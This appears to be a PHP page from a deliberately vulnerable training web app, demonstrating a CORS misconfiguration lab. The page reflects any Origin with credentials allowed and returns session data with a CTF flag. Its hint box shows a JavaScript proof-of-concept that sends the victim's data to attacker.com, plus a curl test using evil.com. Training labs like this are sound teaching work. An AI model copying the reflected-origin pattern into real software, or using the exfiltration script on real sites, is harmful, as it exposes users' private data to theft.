<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
// VULNERABLE CORS - reflects any Origin
$origin = $_SERVER['HTTP_ORIGIN'] ?? '*';
header("Access-Control-Allow-Origin: $origin");
header("Access-Control-Allow-Credentials: true");
header("Access-Control-Allow-Methods: GET, POST, PUT, DELETE");
$page_title = 'CORS Misconfig';
include '../includes/header.php';
siem_log($conn,'WARN','CORS',"CORS request from origin: $origin",'');
$data = ['user_id'=>$_SESSION['user_id'],'username'=>$_SESSION['username'],'role'=>$_SESSION['role'],'secret'=>'flag{CORS_DATA_STOLEN}'];
if(isset($_GET['api'])) { header('Content-Type: application/json'); echo json_encode($data); exit; }
?>
<div class="container">
<div class="page-title">🌍 CORS Misconfiguration</div>
<div class="page-desc">ID: http-03 | HIGH — Reflects any Origin with credentials allowed!</div>
<div class="card">
  <div class="card-title">⚠️ Vulnerable API Response Headers</div>
  <div class="terminal">Access-Control-Allow-Origin: <?php echo htmlspecialchars($origin); ?>
Access-Control-Allow-Credentials: true
← ANY origin allowed with credentials = CRITICAL!</div>
  <a href="?api=1" class="btn btn-danger" style="margin-top:10px;">View Sensitive API Response</a>
</div>
<div class="hint-box hint-danger"><div class="hint-title">⚡ CORS Exploit PoC</div>
<div class="terminal">&lt;script&gt;
fetch('http://localhost/vulnapp/labs/cors_misconfig.php?api=1',{credentials:'include'})
  .then(r=>r.json()).then(d=>fetch('http://attacker.com?data='+JSON.stringify(d)));
&lt;/script&gt;</div>
<br>Host on evil.com — when victim visits, their data is sent to attacker!
</div>
<div class="hint-box hint-tip" style="margin-top:8px;"><div class="hint-title">🔧 Test with curl</div>
<code>curl -H "Origin: https://evil.com" -I http://localhost/vulnapp/labs/cors_misconfig.php</code><br>
Check if ACAO reflects evil.com!
</div>
</div>
<?php include '../includes/footer.php'; ?>
